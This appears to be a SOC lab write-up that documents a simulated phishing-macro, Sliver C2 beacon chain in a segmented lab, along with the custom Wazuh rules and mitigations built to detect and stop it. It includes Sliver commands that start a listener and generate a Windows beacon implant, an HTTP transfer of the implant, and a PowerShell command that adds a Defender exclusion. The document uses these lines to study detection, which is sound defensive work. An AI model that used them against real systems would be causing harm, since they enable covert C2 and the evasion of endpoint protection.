# Infection Chain: Phishing → Execution → C2 — Blue Team Analysis

> A full Delivery → Execution → Command & Control chain, documented from the SOC side: what the SIEM catches, what it misses, and how each gap was closed.

This scenario runs the most common infection chain a SOC analyst sees, inside a controlled and segmented lab: an Office document with a macro that starts a child process, which then opens a C2 channel back to the attacker. The main finding: the beacon was caught on the endpoint layer (Sysmon + a Wazuh rule) but the network IDS (Suricata) never saw it, because the traffic was encrypted with HTTPS. That is a working example of why C2 detection needs more than one layer and cannot rely on network signatures alone.

To see why the beacon crossed pfSense without Suricata noticing, check [how the network is segmented and where the IDS inspects traffic](https://github.com/thomas-cybersec/Projects/tree/main/home-soc-lab).

---

## Executive summary

The focus here is not the attack, it is the **detection**. For every step in the chain this document records what telemetry it produces, which SIEM rules fire (and which do not), and what custom rules had to be written to close the gaps.

**Main result:** the C2 beacon was caught on the *endpoint* layer (Sysmon + a custom Wazuh rule), but it was **invisible to the network IDS (Suricata)** because the channel was encrypted with HTTPS. That contrast shows why modern C2 detection needs layers and cannot depend on network signatures alone.

**Scope note.** The lab has no mail server, no mail filter and no real victim user. The *delivery* step is **simulated**: we assume the mail got through, and the focus is detection **after execution**. The accurate description is "post-delivery simulation → execution → C2 → detection".

---

## Network and firewall setup

**Firewall policy.** The base policy is **default deny** between all zones; only what the use case needs is allowed. Rules in effect on REDDMZ during the C2 phase:

| # | Proto | Source | Destination | Port | Purpose |
|---|---|---|---|---|---|
| 1 | TCP | 192.168.20.10 | 192.168.30.10 (Wazuh) | 1514–1515 | Agent telemetry → manager |
| 2 | TCP | 192.168.20.10 | 192.168.10.10 (Kali) | 443 | C2 beacon path |

---

## Phase 1 — Scenario design and network isolation

### Design decisions

**The attacker (Kali) sits in an internal ATK zone, not on the WAN.** Between internal zones pfSense only routes, it does not apply NAT. So Suricata sees the beacon traffic *before NAT*, with the real IP of the compromised host (`192.168.20.10`). That makes it easy to match the network alert with the endpoint event from the same host. On top of that, with no route to the WAN during the C2 phase, containment is built into the design.

**Defender state: updated, with the version written down.** So that the claim "the endpoint detects the implant" can be repeated and defended, Defender was updated first.

```
AMEngineVersion : 1.1.26070.7   | AMProductVersion : 4.18.26070.9 | AntivirusSignatureVersion : 1.457.96.0  
```

### Validation

**Traffic containment (from WinSrv):**

```powershell
Test-NetConnection 8.8.8.8 -Port 443
# TcpTestSucceeded : False   → the victim does NOT reach the Internet (containment OK)
```

**Beacon path (from WinSrv):**

```powershell
Test-NetConnection 192.168.10.10 -Port 443
# No listener on Kali → False (the host replies RST: port closed)
# Listener running    → True  (full TCP handshake)
```

> **Why it returns `False` with no listener.** `Test-NetConnection` runs an end-to-end TCP test: it needs the full *three-way handshake*, which cannot complete if nothing is listening on the other side. That is why it reports `False` even when the firewall allows the traffic. In other words, it checks that a **session can be established**, not just that a firewall rule exists.

### Getting Defender ready

Updating the signatures needed temporary Internet access. Since WinSrv is default-deny, outbound DNS and HTTPS were opened for a short while to update Defender, then **closed right after**, and containment was checked again.

---

## Phase 2 — Delivery and Execution

### Demo macro (harmless)

Microsoft Office was installed on WinSrv so macros could run inside Word itself, and a macro-enabled document (`Lab_Demo_Delivery.docm`) was created with this **demo-only** macro:

```vba
Private Sub Document_Open()
    Dim cmd As String
    cmd = "powershell.exe -NoExit -Command ""Write-Host 'LAB DEMO - Macro ejecutado'; " & _
          "Set-Content -Path C:\Users\Public\macro_demo_marker.txt " & _
          "-Value ('Ejecutado por macro VBA - ' + (Get-Date))"""
    Shell cmd, vbNormalFocus
End Sub
```

The macro opens a visible `powershell.exe`. Its only job is to **reproduce the process tree** `winword.exe → powershell.exe`, which in endpoint telemetry looks exactly the same as a weaponized macro (Sysmon EID 1, whether the macro is harmless or not).

![Macro code in the VBA editor](img/02-macro-vba.png)

*Macro code in the VBA editor.*

### Sysmon EID 1 and custom rule 100200

Opening the document and enabling content produced the expected Sysmon EID 1 event, but Wazuh never raised it to an alert. So this custom rule was written.

```xml
<rule id="100200" level="12">
  <if_group>sysmon_event1</if_group>
  <field name="win.eventdata.parentImage" type="pcre2">(?i)winword\.exe</field>
  <field name="win.eventdata.image" type="pcre2">(?i)powershell\.exe</field>
  <description>Word lanzo PowerShell como hijo - posible macro malicioso (T1204.002)</description>
  <mitre><id>T1204.002</id><id>T1059.001</id></mitre>
</rule>
```

After restarting the manager and running the macro again, rule **100200 (level 12)** fired as expected.

![Alert 100200 in Security Events](img/02-alerta-100200.png)

---

## Phase 3 — Command & Control (Sliver)

The C2 server was set up on Kali by installing **Sliver** (the `devel` build from the repos). An HTTPS listener was started and the Windows implant was generated:

```
# Listener (inside sliver-server):
https --lhost 192.168.10.10 --lport 443

# Implant generation:
generate beacon --http 192.168.10.10:443 --os windows --arch amd64 --save /home/kali
```

The resulting binary (`ACCURATE_EXCHANGE`) was **renamed to `implante2.exe`** and moved to WinSrv over HTTP from the attacker machine (`python3 -m http.server`), the same way a real dropper would do it (T1105).

**The moment it touched disk, Defender caught and deleted the implant in real time** (`Test-Path → False`), flagging it as **`Trojan:Win32/Gracing.I`** (severity 5). The detection also reached the SIEM through rule **92207 (level 12)**. So a Sliver implant with no extra obfuscation was caught by the endpoint layer **before it ever ran**, with the signature version pinned back in Phase 1.

![Trojan:Win32/Gracing.I detection](img/03-defender-gracing.png)

To analyze the later layers (the C2 actually running), a **Defender exclusion** was needed, standing in for an implant that MANAGED TO EVADE THE ANTIVIRUS:

```powershell
Add-MpPreference -ExclusionPath "C:\Users\Public"
```

> **What is real and what is not.** The exclusion is artificial: the analyst added it, the implant did not evade anything. In a real attack this would be done with obfuscation or packing. It is a **lab condition, written down on purpose**, not an attacker action: it simulates the post-evasion case so the deeper layers can be studied. Nothing here claims that Sliver evades Defender — it does not: it was caught as `Gracing.I`.

With the exclusion in place, the implant ran and opened the C2 channel: beacon `ACCURATE_EXCHANGE`, http(s) transport, callback from `192.168.20.10` to `192.168.10.10:443` with jitter around 60s.

![Sliver console with the live beacon](img/03-beacon-vivo.png)

---

## Phase 4 — Detecting the Command & Control

### Sysmon EID 3 and custom rule 100201

Every beacon callback produced a Sysmon EID 3 event (outbound connection from `implante2.exe` to `192.168.10.10:443`). The timestamps showed a **steady rhythm with jitter (~60–75 s)**, the timing pattern of a C2 — a regular heartbeat, not a one-off connection.

Same as with EID 1, **the event was logged by Sysmon on Windows but did not show up as an alert in Wazuh.** The reason: Wazuh puts EID 3 at **level 0 (silenced)** by default, and only raises it for specific cases (RDP and WinRM). So another custom rule was written.

```xml
<rule id="100201" level="12">
  <if_group>sysmon_event3</if_group>
  <field name="win.eventdata.image" type="pcre2">(?i)implante2\.exe</field>
  <field name="win.eventdata.destinationPort" type="pcre2">^443$</field>
  <description>Conexion C2 saliente detectada - beacon Sliver (T1071)</description>
  <mitre><id>T1071</id></mitre>
</rule>
```

Rule **100201 (level 12)** fired over and over — one alert per callback — turning a silenced event into a visible alert with source and destination IPs and the T1071 mapping.

![100201 alerts showing the beacon rhythm](img/04-alerta-100201.png)

### Suricata — the HTTPS blind spot

Suricata was deployed on pfSense over the REDDMZ interface in IDS mode (no blocking, so the C2 under observation would not be cut off), with the ET Open and ABUSE.ch SSL Blacklist rulesets enabled.

Suricata produced no alert for the C2. The channel is encrypted (HTTPS/TLS). In a real environment, visibility would come back with **SSL/TLS inspection** through an NGFW or an intercepting proxy, with the trade-offs that brings.

![Suricata alerts, with the beacon missing from them](img/04-suricata-alerts.png)

### The same beacon, two layers

| Layer | Mechanism | Detected? | Why |
|---|---|---|---|
| **Endpoint** | Sysmon EID 3 + rule 100201 | ✅ Yes | Runs on the host, sees the process and the destination, encryption does not matter |
| **Network** | Suricata IDS (passive) | ❌ No | HTTPS hides the payload; with no TLS decryption there is no signature to match |

This contrast is the case for layered defense: a SOC with only a network IDS would be blind to this C2. The endpoint layer is what holds the detection up.

---

## Limits of this scenario

- **Delivery is simulated.** There is no mail server and no victim user; successful delivery is assumed. The accurate description is "post-delivery simulation → execution → C2 → detection".
- **The macro is harmless.** It only produces the process tree, it carries no dropper. In endpoint telemetry it is indistinguishable from a weaponized macro.
- **The Defender exclusion is artificial.** It is a lab condition set up to study the later layers, not a real evasion by the implant (which was caught as `Gracing.I`).
- **The C2 points at a private IP.** The ATK zone stands in for the external, untrusted segment; in production the C2 would resolve to a public IP. This is a standard lab convention.

---

## Conclusions

The scenario reproduces and detects a full infection chain, and its value is in the gap analysis: two endpoint detection gaps were found and closed (rules 100200 and 100201), and the blind spot of network detection against encrypted C2 was shown in practice. Together they illustrate three principles of SOC work:

1. **Two gates** — an event showing up in Sysmon does not mean it becomes an alert in the SIEM; those are two separate things. Both detections in this scenario passed the first gate and stopped at the second until rules 100200 and 100201 were written.
2. **Alert level is not real severity** — the analyst's reasoning over the raw evidence comes before the severity number.
3. **Layered defense** — the endpoint layer caught what the network could not see because of encryption.

---

## MITRE ATT&CK mapping

The full chain, in the order the attack ran:

| Order | Technique | ID | Stage in the scenario |
|---|---|---|---|
| 1 | Phishing | T1566 | Delivery (simulated) |
| 2 | User Execution: Malicious File | T1204.002 | Opening the `.docm` and enabling the macro |
| 3 | Command and Scripting Interpreter: PowerShell | T1059.001 | Child process `powershell.exe` |
| 4 | Ingress Tool Transfer | T1105 | Moving the implant from the attacker machine |
| 5 | Application Layer Protocol (C2) | T1071 | Sliver beacon over HTTPS |
| — | Valid Accounts | T1078 | Context (mapping of the failed logon attempt) |

---

## Appendix — Technical reference

**Custom rules written**

| ID | Level | Group | Condition | MITRE |
|---|---|---|---|---|
| 100200 | 12 | sysmon_event1 | parentImage=winword.exe AND image=powershell.exe | T1204.002, T1059.001 |
| 100201 | 12 | sysmon_event3 | image=implante2.exe AND destinationPort=443 | T1071 |

## Final SOC phase

### Mitigation — how to stop this attack in production

The lab was set up on purpose with conditions that favour the attacker (macros enabled, a Defender exclusion, no mail filtering) so the whole detection chain could be watched. In a real environment, several of these controls would have **stopped or caught the attack long before it reached the C2**. The defenses below are grouped by stage of the chain.

**1. Delivery — block the way in**

The most effective control is keeping the document from arriving and running at all:

- **Mail filtering and sandboxing.** A mail gateway (Defender for Office 365, Proofpoint, and others) detonates attachments in a sandbox before delivery, blocking the malicious `.docm` before the user ever sees it.
- **Mark of the Web (MOTW) and Protected View.** Documents downloaded from the Internet or received by mail open in Protected View with macros blocked by default. Microsoft has blocked VBA macros in files with MOTW since 2022 — that alone stops most `.docm` files that arrive by mail.
- **User awareness.** The T1204.002 step depends on the victim enabling content. Anti-phishing training brings the click rate down.

**2. Execution — stop the macro from running**

If the document gets through anyway, cut the execution:

- **Disable macros by GPO.** "Block macros from running in Office files from the Internet" (`User Configuration → Administrative Templates → Microsoft Word → Macro Settings`). This is the most direct control against this scenario.
- **Attack Surface Reduction (ASR).** Defender's ASR rules specifically block Office applications from creating child processes ("Block all Office applications from creating child processes"). This rule **would have cut `winword → powershell` at the source**, before the process tree was ever created.
- **Constrained Language Mode + AMSI.** They limit what PowerShell can run and force deobfuscated content through Defender in memory before it executes.

**3. Command & Control — cut the channel**

If the implant does run, go after the C2:

- **No direct Internet access from endpoints.** All outbound traffic should go through a proxy that authenticates, logs and filters by destination reputation. A beacon heading to an unknown IP or domain gets blocked or alerted on.
- **Egress filtering on the firewall.** Restrictive outbound rules (default-deny on the way out too) keep a compromised host from reaching an arbitrary C2. In this lab, the containment design did that job.
- **SSL/TLS inspection (break-and-inspect).** This is the answer to the blind spot from Phase 4: it decrypts traffic at the perimeter so the IDS can inspect the beacon payload, with the trade-offs already mentioned (privacy, performance, certificate pinning).
- **Minimal, audited AV exclusions.** The `C:\Users\Public` exclusion used in the lab (artificially, and documented as such) is exactly the kind of setting an attacker looks for. In production, exclusions should be few, justified and audited.

**Where the chain would have broken.** In a hardened environment, the ASR rule "Office must not create child processes" or the macro block by GPO would have stopped the attack in **Phase 2**, and it would never have reached the C2. That is the point of layered defense: the more controls you stack, the earlier the chain breaks.
